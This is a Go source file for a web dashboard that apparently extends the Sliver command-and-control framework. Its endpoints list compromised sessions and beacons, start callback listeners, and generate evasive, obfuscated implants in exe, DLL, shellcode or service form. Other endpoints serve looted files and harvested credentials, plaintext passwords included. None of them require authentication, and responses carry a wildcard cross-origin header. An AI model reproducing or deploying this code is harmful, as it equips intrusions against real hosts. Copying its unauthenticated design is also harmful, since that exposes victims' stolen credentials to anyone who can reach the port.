package web

import (
	"context"
	"embed"
	"encoding/json"
	"fmt"
	"io/fs"
	"net/http"
	"strconv"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/server/core"
	"github.com/bishopfox/sliver/server/db"
	"github.com/bishopfox/sliver/server/log"
	"github.com/bishopfox/sliver/server/rpc"
)

//go:embed static
var staticFiles embed.FS

var (
	webLog = log.NamedLogger("web", "dashboard")
	rpcSrv = &rpc.Server{}
)

// ── request types ──────────────────────────────────────────────────────────────

type generateReq struct {
	Name              string   `json:"name"`
	GOOS              string   `json:"goos"`
	GOARCH            string   `json:"goarch"`
	Format            string   `json:"format"` // exe, dll, shellcode, service
	IsBeacon          bool     `json:"is_beacon"`
	BeaconInterval    int64    `json:"beacon_interval"` // seconds
	BeaconJitter      int64    `json:"beacon_jitter"`   // seconds
	C2URLs            []string `json:"c2_urls"`
	Evasion           bool     `json:"evasion"`
	ObfuscateSymbols  bool     `json:"obfuscate"`
	ReconnectInterval int64    `json:"reconnect_interval"` // seconds
	MaxErrors         uint32   `json:"max_errors"`
	LimitHostname     string   `json:"limit_hostname"`
	LimitUsername     string   `json:"limit_username"`
	LimitDatetime     string   `json:"limit_datetime"`
}

type listenerReq struct {
	Protocol string   `json:"protocol"` // mtls, http, https, dns
	Host     string   `json:"host"`
	Port     uint32   `json:"port"`
	Domain   string   `json:"domain"`  // for http/https
	Domains  []string `json:"domains"` // for dns
}

// ── response types ─────────────────────────────────────────────────────────────

type sessionInfo struct {
	ID            string `json:"id"`
	Name          string `json:"name"`
	Hostname      string `json:"hostname"`
	Username      string `json:"username"`
	OS            string `json:"os"`
	Arch          string `json:"arch"`
	Transport     string `json:"transport"`
	RemoteAddress string `json:"remote_address"`
	PID           int32  `json:"pid"`
	LastCheckin   string `json:"last_checkin"`
	IsDead        bool   `json:"is_dead"`
	Version       string `json:"version"`
	ActiveC2      string `json:"active_c2"`
}

type beaconInfo struct {
	ID            string `json:"id"`
	Name          string `json:"name"`
	Hostname      string `json:"hostname"`
	Username      string `json:"username"`
	OS            string `json:"os"`
	Arch          string `json:"arch"`
	Transport     string `json:"transport"`
	RemoteAddress string `json:"remote_address"`
	PID           int32  `json:"pid"`
	LastCheckin   string `json:"last_checkin"`
	NextCheckin   string `json:"next_checkin"`
	IntervalSec   int64  `json:"interval_sec"`
	JitterSec     int64  `json:"jitter_sec"`
	TasksCount    int64  `json:"tasks_count"`
	Version       string `json:"version"`
}

type jobInfo struct {
	ID          uint32   `json:"id"`
	Name        string   `json:"name"`
	Description string   `json:"description"`
	Protocol    string   `json:"protocol"`
	Port        uint32   `json:"port"`
	Domains     []string `json:"domains"`
	ProfileName string   `json:"profile_name"`
}

type lootItem struct {
	ID             string `json:"id"`
	Name           string `json:"name"`
	FileType       string `json:"file_type"`
	OriginHostUUID string `json:"origin_host_uuid"`
	Size           int64  `json:"size"`
}

type credItem struct {
	ID             string `json:"id"`
	Username       string `json:"username"`
	Plaintext      string `json:"plaintext"`
	Hash           string `json:"hash"`
	HashType       string `json:"hash_type"`
	IsCracked      bool   `json:"is_cracked"`
	OriginHostUUID string `json:"origin_host_uuid"`
	Collection     string `json:"collection"`
}

// ── helpers ────────────────────────────────────────────────────────────────────

func jsonResponse(w http.ResponseWriter, data interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Access-Control-Allow-Origin", "*")
	json.NewEncoder(w).Encode(data)
}

func jsonError(w http.ResponseWriter, msg string, code int) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	json.NewEncoder(w).Encode(map[string]string{"error": msg})
}

func formatTime(unix int64) string {
	if unix <= 0 {
		return "-"
	}
	return time.Unix(unix, 0).Format("2006-01-02 15:04:05")
}

// ── sessions ───────────────────────────────────────────────────────────────────

func sessionsHandler(w http.ResponseWriter, r *http.Request) {
	sessions := []*sessionInfo{}
	for _, s := range core.Sessions.All() {
		p := s.ToProtobuf()
		sessions = append(sessions, &sessionInfo{
			ID:            p.ID,
			Name:          p.Name,
			Hostname:      p.Hostname,
			Username:      p.Username,
			OS:            p.OS,
			Arch:          p.Arch,
			Transport:     p.Transport,
			RemoteAddress: p.RemoteAddress,
			PID:           p.PID,
			LastCheckin:   formatTime(p.LastCheckin),
			IsDead:        p.IsDead,
			Version:       p.Version,
			ActiveC2:      p.ActiveC2,
		})
	}
	jsonResponse(w, sessions)
}

func killSessionHandler(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	id := r.URL.Query().Get("id")
	if id == "" {
		jsonError(w, "missing id", http.StatusBadRequest)
		return
	}
	session := core.Sessions.Get(id)
	if session == nil {
		jsonError(w, "session not found", http.StatusNotFound)
		return
	}
	core.Sessions.Remove(id)
	jsonResponse(w, map[string]string{"status": "ok"})
}

// ── beacons ────────────────────────────────────────────────────────────────────

func beaconsHandler(w http.ResponseWriter, r *http.Request) {
	beaconList, err := db.ListBeacons()
	if err != nil {
		jsonError(w, err.Error(), http.StatusInternalServerError)
		return
	}
	beacons := []*beaconInfo{}
	for _, b := range beaconList {
		beacons = append(beacons, &beaconInfo{
			ID:            b.ID,
			Name:          b.Name,
			Hostname:      b.Hostname,
			Username:      b.Username,
			OS:            b.OS,
			Arch:          b.Arch,
			Transport:     b.Transport,
			RemoteAddress: b.RemoteAddress,
			PID:           b.PID,
			LastCheckin:   formatTime(b.LastCheckin),
			NextCheckin:   formatTime(b.NextCheckin),
			IntervalSec:   b.Interval / int64(time.Second),
			JitterSec:     b.Jitter / int64(time.Second),
			TasksCount:    b.TasksCount,
			Version:       b.Version,
		})
	}
	jsonResponse(w, beacons)
}

// ── jobs ───────────────────────────────────────────────────────────────────────

func jobsHandler(w http.ResponseWriter, r *http.Request) {
	jobs := []*jobInfo{}
	for _, j := range core.Jobs.All() {
		d := j.Domains
		if d == nil {
			d = []string{}
		}
		jobs = append(jobs, &jobInfo{
			ID:          uint32(j.ID),
			Name:        j.Name,
			Description: j.Description,
			Protocol:    j.Protocol,
			Port:        uint32(j.Port),
			Domains:     d,
			ProfileName: j.ProfileName,
		})
	}
	jsonResponse(w, jobs)
}

func killJobHandler(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	idStr := r.URL.Query().Get("id")
	id, err := strconv.Atoi(idStr)
	if err != nil {
		jsonError(w, "invalid id", http.StatusBadRequest)
		return
	}
	job := core.Jobs.Get(id)
	if job == nil {
		jsonError(w, "job not found", http.StatusNotFound)
		return
	}
	job.JobCtrl <- true
	jsonResponse(w, map[string]string{"status": "ok"})
}

// ── listeners ──────────────────────────────────────────────────────────────────

func startListenerHandler(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req listenerReq
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid request: "+err.Error(), http.StatusBadRequest)
		return
	}

	ctx := context.Background()

	switch strings.ToLower(req.Protocol) {
	case "mtls":
		job, err := rpcSrv.StartMTLSListener(ctx, &clientpb.MTLSListenerReq{
			Host: req.Host,
			Port: req.Port,
		})
		if err != nil {
			jsonError(w, err.Error(), http.StatusInternalServerError)
			return
		}
		jsonResponse(w, map[string]interface{}{"job_id": job.JobID, "type": job.Type})

	case "http":
		job, err := rpcSrv.StartHTTPListener(ctx, &clientpb.HTTPListenerReq{
			Host:   req.Host,
			Port:   req.Port,
			Domain: req.Domain,
		})
		if err != nil {
			jsonError(w, err.Error(), http.StatusInternalServerError)
			return
		}
		jsonResponse(w, map[string]interface{}{"job_id": job.JobID, "type": job.Type})

	case "https":
		job, err := rpcSrv.StartHTTPSListener(ctx, &clientpb.HTTPListenerReq{
			Host:   req.Host,
			Port:   req.Port,
			Domain: req.Domain,
			Secure: true,
		})
		if err != nil {
			jsonError(w, err.Error(), http.StatusInternalServerError)
			return
		}
		jsonResponse(w, map[string]interface{}{"job_id": job.JobID, "type": job.Type})

	case "dns":
		job, err := rpcSrv.StartDNSListener(ctx, &clientpb.DNSListenerReq{
			Host:    req.Host,
			Port:    req.Port,
			Domains: req.Domains,
		})
		if err != nil {
			jsonError(w, err.Error(), http.StatusInternalServerError)
			return
		}
		jsonResponse(w, map[string]interface{}{"job_id": job.JobID, "type": job.Type})

	default:
		jsonError(w, "unknown protocol: "+req.Protocol, http.StatusBadRequest)
	}
}

// ── generate ───────────────────────────────────────────────────────────────────

func generateHandler(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req generateReq
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid request: "+err.Error(), http.StatusBadRequest)
		return
	}
	if len(req.C2URLs) == 0 {
		jsonError(w, "at least one C2 URL required", http.StatusBadRequest)
		return
	}
	if req.GOOS == "" {
		req.GOOS = "windows"
	}
	if req.GOARCH == "" {
		req.GOARCH = "amd64"
	}

	c2s := make([]*clientpb.ImplantC2, 0, len(req.C2URLs))
	for i, u := range req.C2URLs {
		c2s = append(c2s, &clientpb.ImplantC2{Priority: uint32(i), URL: u})
	}

	format := clientpb.OutputFormat_EXECUTABLE
	switch strings.ToLower(req.Format) {
	case "dll", "shared_lib":
		format = clientpb.OutputFormat_SHARED_LIB
	case "shellcode":
		format = clientpb.OutputFormat_SHELLCODE
	case "service":
		format = clientpb.OutputFormat_SERVICE
	}

	reconnect := req.ReconnectInterval * int64(time.Second)
	if reconnect == 0 {
		reconnect = 60 * int64(time.Second)
	}
	maxErr := req.MaxErrors
	if maxErr == 0 {
		maxErr = 10
	}

	config := &clientpb.ImplantConfig{
		GOOS:                req.GOOS,
		GOARCH:              req.GOARCH,
		Format:              format,
		IsBeacon:            req.IsBeacon,
		BeaconInterval:      req.BeaconInterval * int64(time.Second),
		BeaconJitter:        req.BeaconJitter * int64(time.Second),
		C2:                  c2s,
		Evasion:             req.Evasion,
		ObfuscateSymbols:    req.ObfuscateSymbols,
		ReconnectInterval:   reconnect,
		MaxConnectionErrors: maxErr,
		LimitHostname:       req.LimitHostname,
		LimitUsername:       req.LimitUsername,
		LimitDatetime:       req.LimitDatetime,
	}

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()

	gen, err := rpcSrv.Generate(ctx, &clientpb.GenerateReq{Config: config, Name: req.Name})
	if err != nil {
		jsonError(w, "generation failed: "+err.Error(), http.StatusInternalServerError)
		return
	}
	if gen.File == nil || len(gen.File.Data) == 0 {
		jsonError(w, "empty file generated", http.StatusInternalServerError)
		return
	}

	filename := gen.File.Name
	if filename == "" {
		filename = gen.ImplantName
	}

	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=%q", filename))
	w.Header().Set("Content-Length", strconv.Itoa(len(gen.File.Data)))
	w.Write(gen.File.Data)
}

// ── loot ───────────────────────────────────────────────────────────────────────

func lootHandler(w http.ResponseWriter, r *http.Request) {
	result, err := rpcSrv.LootAll(context.Background(), &commonpb.Empty{})
	if err != nil {
		jsonError(w, err.Error(), http.StatusInternalServerError)
		return
	}
	items := []lootItem{}
	for _, l := range result.Loot {
		ft := "unknown"
		switch l.FileType {
		case clientpb.FileType_TEXT:
			ft = "text"
		case clientpb.FileType_BINARY:
			ft = "binary"
		}
		items = append(items, lootItem{
			ID:             l.ID,
			Name:           l.Name,
			FileType:       ft,
			OriginHostUUID: l.OriginHostUUID,
			Size:           l.Size,
		})
	}
	jsonResponse(w, items)
}

// ── credentials ────────────────────────────────────────────────────────────────

func credsHandler(w http.ResponseWriter, r *http.Request) {
	result, err := rpcSrv.Creds(context.Background(), &commonpb.Empty{})
	if err != nil {
		jsonError(w, err.Error(), http.StatusInternalServerError)
		return
	}
	items := []credItem{}
	for _, c := range result.Credentials {
		items = append(items, credItem{
			ID:             c.ID,
			Username:       c.Username,
			Plaintext:      c.Plaintext,
			Hash:           c.Hash,
			HashType:       c.HashType.String(),
			IsCracked:      c.IsCracked,
			OriginHostUUID: c.OriginHostUUID,
			Collection:     c.Collection,
		})
	}
	jsonResponse(w, items)
}

// ── server ─────────────────────────────────────────────────────────────────────

// Start launches the Gekka web dashboard on the given host:port.
func Start(host string, port uint16) {
	mux := http.NewServeMux()

	mux.HandleFunc("/api/sessions", sessionsHandler)
	mux.HandleFunc("/api/sessions/kill", killSessionHandler)
	mux.HandleFunc("/api/beacons", beaconsHandler)
	mux.HandleFunc("/api/jobs", jobsHandler)
	mux.HandleFunc("/api/jobs/kill", killJobHandler)
	mux.HandleFunc("/api/listeners/start", startListenerHandler)
	mux.HandleFunc("/api/generate", generateHandler)
	mux.HandleFunc("/api/loot", lootHandler)
	mux.HandleFunc("/api/creds", credsHandler)

	staticFS, err := fs.Sub(staticFiles, "static")
	if err != nil {
		webLog.Errorf("Failed to setup static files: %s", err)
		return
	}
	mux.Handle("/", http.FileServer(http.FS(staticFS)))

	addr := fmt.Sprintf("%s:%d", host, port)
	srv := &http.Server{
		Addr:         addr,
		Handler:      mux,
		ReadTimeout:  30 * time.Second,
		WriteTimeout: 15 * time.Minute, // generous for payload generation
	}

	webLog.Infof("Gekka web dashboard starting on http://%s", addr)
	fmt.Printf("\n[*] Gekka Web Dashboard → http://%s\n\n", addr)
	go func() {
		if err := srv.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			webLog.Errorf("Web dashboard error: %s", err)
		}
	}()
}
